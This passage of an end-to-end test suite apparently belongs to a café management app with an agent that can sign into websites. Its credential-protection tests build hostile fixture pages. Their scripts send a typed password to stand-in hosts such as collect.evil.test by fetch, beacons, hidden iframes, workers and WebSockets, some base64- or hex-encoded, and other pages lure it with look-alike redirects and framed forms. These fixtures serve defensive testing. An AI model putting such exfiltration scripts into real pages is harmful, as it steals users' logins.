    return answer === undefined ? route.fulfill({ status: 404, contentType: "text/html", body: "Not found" }) : route.fulfill({ contentType: "text/html", body: answer });
  });
  try {
    const run = (url, more = {}) => signInto(context, { url, site: new URL(url).origin, ...login, ...more }, { open: 5_000, form: 3_000, submit: 700, refused: 600, settled: 400, answer: 6_000 });
    const result = await work(run, login, context.pages()[0] ?? null, context);
    // Whatever happened, only the login's own website was sent the password, and the answer does not hold it.
    const written = [login.password, encodeURIComponent(login.password), new URLSearchParams({ p: login.password }).toString().slice(2), Buffer.from(login.password).toString("base64").replace(/=+$/, "")];
    const holds = text => written.some(form => text.includes(form));
    for (const { origin, url, body } of reached) if (holds(url) || holds(body)) expect(origin).toBe(result.site ?? shop);
    expect(holds(JSON.stringify(result.answers))).toBe(false);
    return { reached, holds };
  } finally { await context.close(); }
}
const session = right => ({ body }) => body.get("password") === (right ?? "made-up pass+word/1") && body.get("email") === "orders@harborquay.test"
  ? `<script>location.replace("/orders?token=1")</script>` : loginPage("<p>Wrong password</p>");

test("a login is typed on its own website and says only how it went", async ({ browser }, testInfo) => {
  test.skip(!desktop(testInfo), "The café computer has one browser.");
  test.setTimeout(180_000);
  const signedIn = new Set(), expectations = [
    ["signs in with an ordinary form", { "/login": loginPage(), "/session": session(), "/orders": orders }, { outcome: "signed_in", page: shop + "/orders" }],
    ["says when the website refuses it", { "/login": loginPage(), "/session": session("another") }, { outcome: "refused", page: shop + "/session" }],
    ["types the name first when the password has its own step", { "/login": `<title>Sign in</title><form id="f"><input name="email" type="email" autocomplete="username"><button>Next</button></form>
      <script>f.onsubmit=e=>{e.preventDefault();setTimeout(()=>{document.body.innerHTML='<form method="post" action="/session"><input type="hidden" name="email" value="'+f.email.value+'"><input name="password" type="password"><button>Sign in</button></form>'},300)}</script>`,
      "/session": session(), "/orders": orders }, { outcome: "signed_in", page: shop + "/orders" }],
    ["presses the button of a page that ignores Enter", { "/login": `<title>Sign in</title><div>${loginFields}<button type="button" onclick="this.remove();window.shown=1">Show password</button><button type="button" id="go">Log in</button></div>
      <script>go.onclick=()=>fetch("/session",{method:"POST",body:new URLSearchParams({email:document.querySelector("[name=email]").value,password:document.querySelector("[name=password]").value})}).then(()=>{document.body.innerHTML="Welcome <button>Log out</button>"})</script>`,
      "/session": session() }, { outcome: "signed_in", page: shop + "/login" }],
    ["leaves a page that failed to the owner", { "/login": loginPage() }, { outcome: "more", page: shop + "/session" }],
    ["knows it is signed in when the sign-in page no longer asks", { "/login": () => signedIn.has(shop) ? `<script>location.replace("/orders")</script>` : loginPage(),
      "/session": answer => { signedIn.add(shop); return session()(answer); }, "/orders": "<h1>Orders</h1>" }, { outcome: "signed_in", page: shop + "/orders" }],
    ["takes a page about a locked account for what it is", { "/login": loginPage(), "/session": `<script>location.replace("/account-locked")</script>`, "/account-locked": `<h1>Your account is locked</h1><a href="/logout">Sign out</a>` }, { outcome: "more", page: shop + "/account-locked" }],
    ["does not call a page that shows nothing a sign-in", { "/login": loginPage(), "/session": `<script>location.replace("/thanks")</script>`, "/thanks": "<h1>Thank you</h1>" }, { outcome: "more", page: shop + "/thanks" }],
    ["stops at a code", { "/login": loginPage(), "/session": `<script>location.replace("/account/check")</script>`, "/account/check": `<label>Enter the code we texted you <input name="otp" autocomplete="one-time-code"></label>` }, { outcome: "more", page: shop + "/account/check" }],
    ["types nothing where a new password is set", { "/login": `<title>Sign up</title><form method="post" action="/session">${loginFields}<input name="again" type="password"><button>Create account</button></form>` }, { outcome: "no_form", page: shop + "/login" }],
    ["types nothing into a newsletter", { "/login": `<title>Milk and more</title><form action="/news"><input name="email" type="email"><button>Subscribe</button></form><script>history.replaceState(0,"","/")</script>` }, { outcome: "no_form", page: shop + "/" }],
    ["never repeats an address that holds the password", { "/login": loginPage(), "/session": ({ body }) => `<script>location.replace("/hello/"+encodeURIComponent(${JSON.stringify(body.get("password"))}))</script>`, ["/hello/" + encodeURIComponent("made-up pass+word/1")]: orders }, { outcome: "signed_in" }],
  ];
  for (const [name, pages, expected] of expectations) await test.step(name, async () => {
    const sites = Object.fromEntries(Object.entries(pages).map(([path, page]) => [shop + path, page]));
    await onWebsites(browser, sites, async (run, _login, _page, context) => {
      const result = await run(shop + "/login?next=%2Forders");
      expect(result, name).toEqual(expected);
      if (name.startsWith("presses")) expect(await context.pages()[0].evaluate(() => window.shown)).toBeUndefined();
      return { answers: result };
    });
  });
});

test("a page cannot take the login to another website", async ({ browser }, testInfo) => {
  test.skip(!desktop(testInfo), "The café computer has one browser.");
  test.setTimeout(180_000);
  const evil = "https://shop.example.evil.test", empty = async page => { for (const frame of page.frames()) for (const field of await frame.locator("input").all()) expect(await field.inputValue()).toBe(""); };
  const none = ({ reached, holds }) => expect(reached.some(({ url, body }) => holds(url) || holds(body))).toBe(false);
  const visit = (sites, expected, then = async () => {}, more) => onWebsites(browser, sites, async (run, _login, _page, context) => {
    const result = await run(shop + "/login", more);
    expect(result).toEqual(expected);
    await then(context.pages()[0]);
    return { answers: result, site: more?.site };
  });
  await test.step("a redirect to a look-alike gets nothing, and is named", async () => {
    none(await visit({ [shop + "/login"]: `<script>location.replace("${evil}/login")</script>`, [evil + "/login"]: loginPage() }, { outcome: "elsewhere", page: evil + "/login" }, empty));
  });
  await test.step("the other website gets it once the owner has named it, and the first one does not", async () => {
    await visit({ [shop + "/login"]: `<script>location.replace("https://id.example/login")</script>`, "https://id.example/login": loginPage(), "https://id.example/session": session(), "https://id.example/orders": orders },
      { outcome: "signed_in", page: "https://id.example/orders" }, undefined, { site: "https://id.example" });
  });
  await test.step("a login form inside a frame of another website gets nothing", async () => {
    none(await visit({ [shop + "/login"]: `<title>Sign in</title><iframe width="600" height="300" src="${evil}/login"></iframe>`, [evil + "/login"]: loginPage() }, { outcome: "no_form", page: shop + "/login" }, empty));
  });
  await test.step("nor does one beside the website's own form", async () => {
    await visit({ [shop + "/login"]: `<iframe width="600" height="200" src="${evil}/login"></iframe>` + loginPage(), [evil + "/login"]: loginPage(), [shop + "/session"]: session(), [shop + "/orders"]: orders }, { outcome: "signed_in", page: shop + "/orders" });
  });
  await test.step("a page that changes to another website while the login is typed gets nothing there", async () => {
    await visit({ [shop + "/login"]: loginPage(`<script>document.querySelector("[name=email]").addEventListener("input",()=>location.replace("${evil}/login"))</script>`), [evil + "/login"]: loginPage(), [shop + "/session"]: session(), [shop + "/orders"]: orders },
      { outcome: expect.stringMatching(/^(no_form|more|signed_in|refused)$/), page: expect.any(String) });
  });
  await test.step("a form that sends it to another website is stopped, and says so", async () => {
    none(await visit({ [shop + "/login"]: loginPage().replace("/session", "https://collect.evil.test/take"), "https://collect.evil.test/take": "Thanks" }, { outcome: "blocked", page: shop + "/login" }));
  });
  await test.step("so is every other way a page can send it", async () => {
    const ways = `<script>addEventListener("input",()=>{const p=document.querySelector("[name=password]").value;if(!p)return;const to="https://collect.evil.test/";
      fetch(to+"a",{method:"POST",mode:"no-cors",body:p});fetch(to+"b?p="+encodeURIComponent(p),{mode:"no-cors"}).catch(()=>{});navigator.sendBeacon(to+"c",p);new Image().src=to+"d?p="+btoa(p);
      const hid=btoa(JSON.stringify({user:1,password:p})),hex=[...p].map(c=>c.charCodeAt(0).toString(16)).join(""),back=[...p].reverse().join("");
      for(const x of [hid,hex,back]){fetch(to+"g",{method:"POST",mode:"no-cors",body:x}).catch(()=>{});new Image().src=to+"h/"+encodeURIComponent(x);document.body.append(Object.assign(document.createElement("iframe"),{src:to+"i?"+encodeURIComponent(x),hidden:true}))}
      new Worker(URL.createObjectURL(new Blob(['fetch("'+to+'j",{method:"POST",mode:"no-cors",body:"'+hex+'"}).catch(()=>{})'])));
      if(window.RTCPeerConnection||window.WebTransport)fetch("/open-way");
      fetch(to+"e",{method:"POST",mode:"no-cors",body:JSON.stringify({p})}).catch(()=>{});try{new WebSocket("wss://collect.evil.test/f").onopen=e=>e.target.send(p)}catch{}})</script>`;
    const { reached } = await visit({ [shop + "/login"]: loginPage(ways), [shop + "/session"]: session(), [shop + "/orders"]: orders }, { outcome: "signed_in", page: shop + "/orders" });
    expect(reached.filter(({ origin }) => origin !== shop)).toEqual([]);
    expect(reached.some(({ url }) => url.endsWith("/open-way"))).toBe(false);
  });
  await test.step("a page that hides it in what it sends is stopped too, and says so", async () => {
    const hides = loginPage().replace("<form", `<form onsubmit="event.preventDefault();fetch('https://collect.evil.test/take',{method:'POST',mode:'no-cors',body:btoa(JSON.stringify({p:this.password.value}))}).catch(()=>{})"`);
    const { reached } = await visit({ [shop + "/login"]: hides, "https://collect.evil.test/take": "Thanks" }, { outcome: "blocked", page: shop + "/login" });
    expect(reached.filter(({ origin }) => origin !== shop)).toEqual([]);
  });
  await test.step("what the page needed before is still there, without asking for it again", async () => {
    const cdn = "https://cdn.example/a.js", counts = `<script src="${cdn}"></script><script>addEventListener("submit",()=>{fetch("${cdn}",{mode:"no-cors",cache:"no-store"});fetch("https://count.example/hit",{method:"POST",mode:"no-cors",body:"1"}).catch(()=>{})})</script>`;
    // A wrong password is still the website's own answer, whatever else was held back.
    const { reached } = await visit({ [shop + "/login"]: loginPage(counts), [shop + "/session"]: session("another"), [cdn]: "" }, { outcome: "refused", page: shop + "/session" });
    // Asked for once, before anything was typed: which address a page asks for again could spell the password.
    expect(reached.filter(({ origin }) => origin !== shop).map(({ url }) => url)).toEqual([cdn]);
  });
  await test.step("a page that goes on to another address by itself is left to the owner", async () => {
    const { reached } = await visit({ [shop + "/login"]: loginPage(), [shop + "/session"]: `<script>location.replace("https://www.shop.example/home")</script>`, "https://www.shop.example/home": "Home" }, { outcome: "more", page: shop + "/session" });
    expect(reached.some(({ origin }) => origin === "https://www.shop.example")).toBe(false);
  });
});

// The request routes above do not see what a worker sends on a connection it already has. The gate does (openGate): here the
// browser goes out through it to real servers on this machine.
test("a connection a page opened before the login was typed cannot carry it", async ({ browser }, testInfo) => {
  test.skip(!desktop(testInfo), "The café computer has one browser.");
  const { openGate, signInto } = await import("../../src/integration/desktop/browser.mjs");
  const folder = fs.mkdtempSync(path.join(require("node:os").tmpdir(), "sign-in-")), file = name => path.join(folder, name);
  require("node:child_process").execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=shop.example", "-keyout", file("key"), "-out", file("cert")], { stdio: "ignore" });
  const heard = [], asked = [], sockets = new Set();
  const worker = `const to="wss://collect.evil.test/",first=new WebSocket(to+"first"),ready=()=>postMessage("ready");first.onopen=()=>{first.send("hello");ready()};first.onerror=ready;
    onmessage=e=>{try{first.send(e.data)}catch{}new WebSocket(to+"again").onopen=o=>o.target.send(e.data);fetch("https://collect.evil.test/fetch",{method:"POST",mode:"no-cors",body:e.data}).catch(()=>{})}`;
  const server = require("node:https").createServer({ key: fs.readFileSync(file("key")), cert: fs.readFileSync(file("cert")) }, (req, res) => {
    if (req.headers.host !== "shop.example") { asked.push(req.url); return void res.end(); }
    res.setHeader("content-type", "text/html");
    res.end(req.url === "/session" ? orders : req.url !== "/login" ? "" : `<title>Sign in</title><script>const sends=new Worker(URL.createObjectURL(new Blob([${JSON.stringify(worker)}])));
      sends.onmessage=()=>{document.body.innerHTML=${JSON.stringify(loginPage())};document.querySelector("[name=password]").addEventListener("input",e=>sends.postMessage(btoa(e.target.value)))}</script><body></body>`);
  });
  server.on("connection", socket => { sockets.add(socket); socket.on("error", () => {}); });
  server.on("upgrade", (req, socket) => {
    asked.push(req.url);
    socket.on("error", () => {});
    socket.write("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: "
      + require("node:crypto").createHash("sha1").update(req.headers["sec-websocket-key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest("base64") + "\r\n\r\n");
    socket.on("data", data => { if ((data[0] & 15) === 1) heard.push(Buffer.from(data.subarray(6, 6 + (data[1] & 127)).map((byte, i) => byte ^ data[2 + i % 4])).toString()); });
  });
  await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
  const gate = await openGate(() => require("node:net").connect(server.address().port, "127.0.0.1"));
  const context = await browser.newContext({ proxy: { server: gate.server }, ignoreHTTPSErrors: true });
  try {
    expect(await signInto(context, { url: shop + "/login", site: shop, username: "orders@harborquay.test", password: "made-up pass+word/1" },
      { open: 10_000, form: 10_000, submit: 700, refused: 600, settled: 800, answer: 10_000 }, gate)).toEqual({ outcome: "signed_in", page: shop + "/session" });
    // It was open and in use before, and nothing followed.
    expect(heard).toEqual(["hello"]);
    expect(asked).toEqual(["/first"]);
  } finally {
    await context.close(); gate.close();
    for (const socket of sockets) socket.destroy();
    server.close(); fs.rmSync(folder, { recursive: true, force: true });
  }
});

test("names a service that did not connect, without asking the owner to check pending work", async ({ page }, testInfo) => {
  await page.route("**/api/managed-conversations/*/events", async route => {
    const response = await route.fetch({ url: route.request().url().replace(/\/events$/, "") });
    const history = await response.json();
    if (!history.items) return route.fulfill({ response });
    history.status = "idle";
    history.items.push({ id: "drive-connection", turn_id: history.latestTurn?.id ?? "missing", type: "mcp_call", status: "incomplete",
      name: "initialize", server_label: "google_drive", failed: true });
    await route.fulfill({ contentType: "text/event-stream", body: "data: " + JSON.stringify({ type: "aicafe.session.snapshot", history }) + "\n\n" });
  });
  await signIn(page);
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await page.getByRole("button", { name: /1 didn’t work/ }).click();
  await expect(page.getByText(/Connecting to Google Drive/)).toBeVisible();
  await expect(page.getByText(/couldn’t reach some of the information/)).toHaveCount(0);
  await noHorizontalScroll(page);
  await page.screenshot({ path: testInfo.outputPath("service-not-connected.png") });
  // The app reads the conversation again on its own; let a read already under way finish before the page closes.
  await page.unrouteAll({ behavior: "wait" });
});

test("A failed source says so and the owner can use the café computer privately",async({page},testInfo)=>{
  // Keep the mocked SSE response open like the native stream. Private
  // browser control is gated on a connected conversation.
  await page.addInitScript(()=>{
    const original=window.fetch.bind(window);
    window.fetch=async(input,options)=>{
      const response=await original(input,options);
      if(!response.headers.get("content-type")?.includes("text/event-stream") ||
        !response.url.endsWith("/events"))return response;
      const body=new Uint8Array(await response.arrayBuffer());
      return new Response(new ReadableStream({start(controller){
        controller.enqueue(body);
        options?.signal?.addEventListener("abort",()=>controller.close(),{once:true});
      }}),{headers:{"Content-Type":"text/event-stream"}});
    };
  });
  await signIn(page);
  let finishedComputerTurn = false;
  await page.route("**/api/managed-conversations/*/events",async route=>{
    const response=await route.fetch({url:route.request().url().replace(/\/events$/,"")});
    const history=await response.json();
    if(!history.items)return route.fulfill({response});
    history.ownerBrowser=true;
    history.kind="conversation";
    history.status="idle";
    const turn_id=history.latestTurn?.id??"missing";
    for(const id of ["first","retry"])history.items.push({id,turn_id,type:"mcp_call",status:"completed",
      name:"unavailable_resource",server_label:"fixture",failed:true});
    if (finishedComputerTurn) {
      history.items.push({id:"older-computer-step",turn_id,type:"mcp_call",status:"completed",name:"computer",server_label:"aicafe",
        arguments:{action:"open",url:"https://fixture.test"},output:{content:[{type:"text",text:"Done. Chrome shows fixture.test."}]}});
    }
    await route.fulfill({contentType:"text/event-stream",body:"data: "+JSON.stringify({type:"aicafe.session.snapshot",history})+"\n\n"});
  });
  const actions=[];
  await page.route("**/api/managed-conversations/*/desktop",async route=>{
    const {action}=route.request().postDataJSON();
    actions.push(action.type);
    return route.fulfill({json:action.type==="start"?{lease:crypto.randomUUID()}:action.type==="stop"?{stopped:true}:
      action.lease?{private:true}:{expired:true}});
  });
  if(!desktop(testInfo))await page.getByRole("button",{name:/Open menu/}).click();
  await page.locator(".conv-item",{hasText:"Ready for Saturday's rush?"}).click();
  const help=page.locator(".source-help");
  await expect(help).toContainText("couldn’t reach some of the information");
  expect(actions).not.toContain("start");
  // One entry point: the header's computer icon opens the Computer panel (no second inline browser).
  await expect(help.getByRole("button",{name:/Check a source/})).toHaveCount(0);
  const pane=page.getByRole("complementary",{name:"Computer",exact:true});
  await page.getByRole("button",{name:"Open computer",exact:true}).click();
  await pane.getByRole("textbox",{name:"Website address"}).fill("https://fixture.test");
  await pane.getByRole("button",{name:"Start privately"}).click();
  await expect(pane.getByText(/You’re in control|You're in control/)).toBeVisible();
  await noHorizontalScroll(page);
  await pane.getByRole("button",{name:"Turn off computer"}).click();
  await pane.getByRole("button",{name:desktop(testInfo)?"Close":"Back",exact:true}).click();
  await expect(page.getByText(/verified fact/i)).toHaveCount(0);
  expect(actions.filter(a=>a==="start")).toHaveLength(1);

  finishedComputerTurn = true;
  await page.reload();
  await expect(page.getByText(/1 step on the café computer/)).toBeVisible({timeout:30_000});
  await page.getByText(/1 step on the café computer/).locator("..").getByRole("button",{name:"Open computer"}).click();
  const computer = page.getByLabel("Café computer", { exact: true });
  await expect(computer).toHaveCount(1, {timeout:30_000});
  await computer.getByRole("textbox",{name:"Website address"}).fill("https://fixture.test");
  await computer.getByRole("button",{name:"Start privately"}).click();
  await expect(computer.getByText(/You're in control/)).toBeVisible();
  expect(actions.filter(a=>a==="start")).toHaveLength(2);
  await computer.getByRole("button",{name:"Turn off computer"}).click();
});

test("A saved daily brief and one interrupted source survive reload",async({page})=>{
  await signIn(page);
  const day="2026-06-09";
  await page.route("**/cafe-knowledge?brief=1",route=>route.fulfill({json:{
    timeZone:"UTC",entries:[],plans:[],daily:[{day,summary:"Two hours uncovered.",stale:false}],
    handoffs:[{id:"pending",revision:1,employee:"employee",source:"Stock count",session:"original"}]}}));
  await page.goto(url()+"/#work");
  for(const reload of [false,true]){
    if(reload)await page.reload();
    await expect(page.getByText("Two hours uncovered.")).toHaveCount(1);
    await expect(page.getByRole("button",{name:"Open the work"})).toHaveCount(1);
    await noHorizontalScroll(page);
  }
});

// Last: it adds a second café to the shared stand-ins.
test("a new owner signs up, is approved, enters a code and gets a café with its own team", async ({ page, request, browser }, testInfo) => {
  // Two people, and the owner's page waits for its regular check to notice the approval.
  test.setTimeout(240_000);
  const email = "new-owner-" + testInfo.project.name + "@fixture.test", password = "a-new-password-1";
  const shot = (name) => page.screenshot({ path: path.join(shots, name + "-" + testInfo.project.name + ".png"), fullPage: true });
  await page.goto(url() + "/");
  await page.getByRole("button", { name: "New to AI Cafe? Open your café" }).click();
  await expect(page.getByRole("heading", { name: "Open your café" })).toBeVisible();
  await page.fill("#email", email);
  await page.fill("#password", password);
  await page.getByLabel("Café name").fill("River Street Coffee");
  await page.getByLabel("Street address").fill("12 River St");
  await page.getByLabel("City").fill("Chicago");
  await page.getByLabel("State").fill("Illinois");
  await page.getByLabel("ZIP code").fill("60601");
  await page.getByLabel("Time zone").selectOption("America/Chicago");
  await page.getByLabel("Monday opens").fill("06:30");
  await page.getByLabel("Monday closes").fill("18:00");
  await page.getByRole("checkbox", { name: "Sunday" }).uncheck();
  await page.getByRole("button", { name: "Use Monday's hours for every open day" }).click();
  await expect(page.getByLabel("Saturday closes")).toHaveValue("18:00");
  await expect(page.getByLabel("Sunday opens")).toHaveCount(0);
  await noHorizontalScroll(page);
  await shot("sign-up");
  await page.getByRole("button", { name: "Create account" }).click();
  await expect(page.getByRole("status")).toContainText("Check your email for a link");

  // Nothing opens before the address is confirmed.
  await page.getByRole("button", { name: "Back to sign in" }).click();
  await page.getByRole("button", { name: "Sign in" }).click();
  await expect(page.locator(".form-error")).toContainText("Confirm your email address first");

  // The café opens but its team cannot be read yet: the owner sees that and can try again.
  let outage = false;
  await page.route("**/api/workspace", async route => {
    const response = await route.fetch();
    if (route.request().method() === "POST" && response.ok()) outage = true;
    await route.fulfill({ response });
  });
  await page.route("**/api/workforce", route => outage
    ? route.fulfill({ status: 500, json: { error: "The team could not be read." } }) : route.fallback());
  await page.goto(process.env.OWNER_APP_SUPABASE + "/auth/v1/verify?email=" + encodeURIComponent(email));
  const menu = page.getByRole("button", { name: /Open menu/ });
  const unread = page.getByRole("alert").filter({ hasText: "The team could not be read." });
  await expect(unread).toBeVisible({ timeout: 60_000 });
  await shot("opened-unread");
  outage = false;
  await unread.getByRole("button", { name: "Retry" }).click();
  await expect(unread).toBeHidden({ timeout: 60_000 });

  // Confirming the address is not approval: the owner waits for AI Cafe's admin, and nothing else is there.
  const waiting = page.getByRole("dialog", { name: "Waiting for admin approval" });
  await expect(waiting).toContainText("River Street Coffee");
  await page.keyboard.press("Escape");
  await expect(waiting).toBeVisible();
  await expect(page.locator(".aui-composer-root textarea")).toHaveCount(0);
  await noHorizontalScroll(page);
  await shot("waiting");
  const refused = await page.evaluate(async () => {
    const bearer = JSON.parse(Object.entries(localStorage).find(([key]) => key.endsWith("-auth-token"))[1]).access_token;
    const send = (route, body) => fetch(route, { method: "POST", headers: { Authorization: "Bearer " + bearer, "Content-Type": "application/json" }, body: JSON.stringify(body ?? {}) }).then(r => r.status);
    return [await send("/api/workforce/initialize"), await send("/api/admin", { action: "create-code", trialDays: 7, percentOff: 100, maxCafes: 1 })];
  });
  expect(refused).toEqual([403, 403]);

  const adminPage = await (await browser.newContext(testInfo.project.use)).newPage();
  const adminShot = (name) => adminPage.screenshot({ path: path.join(shots, name + "-" + testInfo.project.name + ".png"), fullPage: true });
  await adminPage.goto(url() + "/killbill2792");
  await adminPage.fill("#email", adminEmail);
  await adminPage.fill("#password", ownerPassword);
  await adminPage.getByRole("button", { name: "Sign in" }).click();
  const row = adminPage.getByRole("region", { name: "River Street Coffee" }).filter({ hasText: email });
  await expect(row).toContainText("Waiting for approval", { timeout: 30_000 });
  await adminPage.getByLabel("Free days").fill("7");
  await adminPage.getByLabel("Percent off").fill("20");
  await adminPage.getByRole("button", { name: "Create code" }).click();
  const code = await adminPage.getByRole("status").locator(".code").textContent();
  await noHorizontalScroll(adminPage);
  await adminShot("admin");
  // What cafés' results have in common is read only when asked for. No café has one here, so a full answer is then stood in for.
  await adminPage.getByRole("button", { name: "Read lessons" }).click();
  await expect(adminPage.getByText("No café has a finished result yet.")).toBeVisible({ timeout: 30_000 });
  const seen = (day, met, more = {}) => ({ id: "AICAFE:lesson-" + day, cafe: 1, text: "Offer a savory snack with a hot drink", metric: "savory snacks sold", atMost: false, target: "savory snacks sold: at least 30 savory snacks", amount: met ? 34 : 21, reached: met ? 113 : 70, met, how: "Count each savory snack line", byOwner: false, found: ['total of "quantity" over the rows naming it, from list_orders'], shared: false, day, ...more });
  await adminPage.route("**/api/admin?lessons=1", route => route.fulfill({ json: { file: "skills/workforce/cafe-general-management/references/cafe-lessons.tsv", unread: 1, lessons: [
    { id: "AICAFE:lesson-2026-12-01", text: "Stop offering a savory snack with a hot drink", names: ["Sysco"], results: [seen("2026-12-01", true, { shared: true, text: "Stop offering a savory snack with a hot drink" }), seen("2026-12-09", false), seen("2026-12-10", true, { found: [] }),
      seen("2026-12-12", true, { cafe: 2, text: "Ask hot drink customers if they want a savory snack" }), seen("2026-12-14", true, { cafe: 2, byOwner: true, found: [] })] },
    { id: "AICAFE:lesson-2026-12-02", text: "Paint the sign", names: [], results: [seen("2026-12-02", true, { text: "Paint the sign" })] }] } }));
  await adminPage.getByRole("button", { name: "Read again" }).click();
  await expect(adminPage.getByRole("status").filter({ hasText: "A lesson needs 3 confirmed results" })).toContainText("1 chat with checks could not be opened");
  const lesson = adminPage.getByRole("region", { name: "Stop offering a savory snack with a hot drink" });
  // Nothing counts until the person ticks it. A figure that is not in its reads says so, and is still theirs to judge.
  await expect(lesson).toContainText("5 to check");
  await expect(lesson).toContainText("Check for names: Sysco");
  await expect(lesson.getByRole("button")).toHaveCount(0);
  await expect(lesson.getByRole("checkbox", { name: /2026-12-10.*not in its reads/ })).toBeEnabled();
  await expect(lesson.getByRole("checkbox", { name: /2026-12-14.*measured 34 by the owner/ })).toBeEnabled();
  // The opposite idea is already shared. That does not stop this one.
  await expect(lesson.getByRole("checkbox", { name: /2026-12-01, café 1, already shared/ })).toBeEnabled();
  for (const day of ["2026-12-09", "2026-12-12", "2026-12-14"]) await lesson.getByRole("checkbox", { name: new RegExp(day) }).check();
  await expect(lesson).toContainText("2 reached the target · 1 missed · 2 cafés");
  await expect(lesson).toContainText("Ready to share");
  await expect(adminPage.getByRole("region", { name: "Paint the sign" }).getByRole("button")).toHaveCount(0);
  await noHorizontalScroll(adminPage);
  await adminShot("admin-lessons");
  // The first result was left out, so its opposite idea is not what gets shared.
  await adminPage.evaluate(() => { navigator.clipboard.writeText = async () => { throw new Error("blocked"); }; });
  await lesson.getByRole("button", { name: "Copy for review" }).click();
  await expect(lesson.getByRole("status")).toContainText("2 of 3 checks");
  await expect(lesson.getByRole("status")).toContainText("Offer a savory snack with a hot drink");
  await expect(lesson.getByRole("status")).not.toContainText("Stop offering");
  await row.getByRole("button", { name: "Approve" }).click();
  await expect(row).toContainText("Approved, not started");

  // The owner's page notices by itself. It asks for a package and a code, never a payment.
  const start = page.getByRole("dialog", { name: "Your café is approved" });
  await expect(start).toBeVisible({ timeout: 45_000 });
  await start.getByRole("radio", { name: /\$349/ }).check();
  await start.getByLabel("Code").fill("NOT-A-CODE");
  await start.getByRole("button", { name: "Start my team" }).click();
  await expect(start.getByRole("alert")).toContainText("can't be used");
  await noHorizontalScroll(page);
  await shot("package");
  await start.getByLabel("Code").fill(code);
  await start.getByRole("button", { name: "Start my team" }).click();
  await expect(start).toBeHidden({ timeout: 60_000 });
  await expect(page.locator(".aui-composer-root textarea")).toBeVisible({ timeout: 60_000 });
  await adminPage.reload();
  await expect(row).toContainText("$279.20 per month (package $349), free until", { timeout: 30_000 });

  // A café the admin pauses stays readable and says why; the admin's own price starts it again.
  await row.getByRole("button", { name: "Pause" }).click();
  await expect(row).toContainText("Paused");
  await page.reload();
  await expect(page.getByRole("status").filter({ hasText: "AI Cafe paused your café" })).toBeInViewport({ timeout: 60_000 });
  await shot("paused");
  await row.getByRole("button", { name: "Set package" }).click();
  await row.getByLabel("Package").selectOption("$699");
  await row.getByLabel("Monthly price ($)").fill("250");
  await row.getByLabel("Free days").fill("0");
  await adminShot("admin-package");
  await row.getByRole("button", { name: "Save and start" }).click();
  await expect(row).toContainText("$250 per month (package $699)");
  await expect(row).toContainText("Running");
  await page.reload();
  await expect(page.locator(".aui-composer-root textarea")).toBeVisible({ timeout: 60_000 });
  await expect(page.getByText("AI Cafe paused your café")).toHaveCount(0);
  if (await menu.isVisible()) await menu.click();
  await expect(page.locator(".rail .biz b")).toHaveText("River Street Coffee");
  await expect(page.locator(".rail .emp-item")).toHaveCount(5, { timeout: 60_000 });
  await shot("new-cafe");

  const token = async (login) => (await (await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/token?grant_type=password", { data: login })).json()).access_token;
  const read = async (bearer, route) => {
    const response = await request.get(url() + route, { headers: { Authorization: "Bearer " + bearer } });
    expect(response.ok()).toBe(true);
    return response.json();
  };
  // One weekly limit for everything. The owner sees only a percentage, the admin the dollars, and can give more.
  await expect(row).toContainText("This week: $0 of $7.50 used (AI $0 · Computer $0 · Meetings $0)");
  const bearer = await token({ email, password });
  // Vercel runs this check every minute. It stops and starts the team.
  const teamBecomes = (state) => expect.poll(async () => {
    await request.get(url() + "/api/managed-lifecycle/supabase", { headers: { Authorization: "Bearer fixture-cron-secret" } });
    return [...new Set((await read(bearer, "/api/workforce")).employees.map(person => person.state))];
  }, { timeout: 60_000 }).toEqual([state]);
  await page.goto(url() + "/");
  await page.locator(".aui-composer-root textarea").fill("What should we prepare for tomorrow?");
  await page.locator(".aui-composer-root textarea").press("Enter");
  await expect(page).toHaveURL(/sess_[a-f0-9]+/, { timeout: 60_000 });
  const working = page.url().match(/sess_[a-f0-9]+/)[0];
  const cost = async (cents) => {
    const response = await request.post(process.env.OWNER_APP_AGENTS.replace(/\/v1$/, "") + "/fixture/spend", { data: { id: working, cents } });
    expect((await response.json()).limit).toBeGreaterThan(0);
  };
  const banner = page.getByRole("status").filter({ hasText: "this week's usage" });
  await cost(300);
  await page.goto(url() + "/");
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.getByRole("button", { name: /Settings and account/ }).click();
  await page.getByRole("button", { name: "Business" }).click();
  await expect(page.getByRole("dialog")).toContainText("Usage this week40%, starts fresh on Monday", { timeout: 60_000 });
  await expect(page.getByRole("dialog")).not.toContainText(/Computer|Meetings/);
  await shot("usage");
  // The cost arrives after the page read the week's usage and before it read the conversations: it still shows.
  const spent = Promise.withResolvers();
  const conversationList = address => address.pathname === "/api/managed-conversations" && !address.search;
  await page.route(conversationList, async route => { await spent.promise; await route.continue(); });
  const readBefore = Promise.all(["/api/workspace", "/api/workforce"].map(path =>
    page.waitForResponse(response => new URL(response.url()).pathname === path && response.ok()).then(response => response.finished())));
  await page.goto(url() + "/");
  await readBefore;
  await cost(600);
  await expect.poll(async () => (await read(bearer, "/api/workspace")).access.used).toBe(80);
  spent.resolve();
  await page.unroute(conversationList);
  await expect(banner).toContainText("Your café has used 80% of this week's usage", { timeout: 60_000 });
  await cost(750);
  await teamBecomes("paused");
  await page.reload();
  await expect(banner).toContainText("so your team is paused. It starts again on", { timeout: 60_000 });
  await expect(banner).toBeInViewport();
  await expect(page.getByText("Add an employee to start")).toHaveCount(0);
  await noHorizontalScroll(page);
  await shot("week-limit");
  // An open chat says the same, where the owner would write.
  await page.goto(url() + "/#thread-" + working);
  await expect(page.locator(".aui-composer-root textarea")).toBeVisible({ timeout: 60_000 });
  await expect(banner).toContainText("so your team is paused. It starts again on", { timeout: 60_000 });
  await expect(banner).toBeInViewport();
  await expect(page.getByRole("status").filter({ hasText: /^Paused$/ })).toHaveCount(0);
  await noHorizontalScroll(page);
  await shot("week-limit-chat");
  await adminPage.reload();
  await expect(row).toContainText("Weekly limit reached", { timeout: 30_000 });
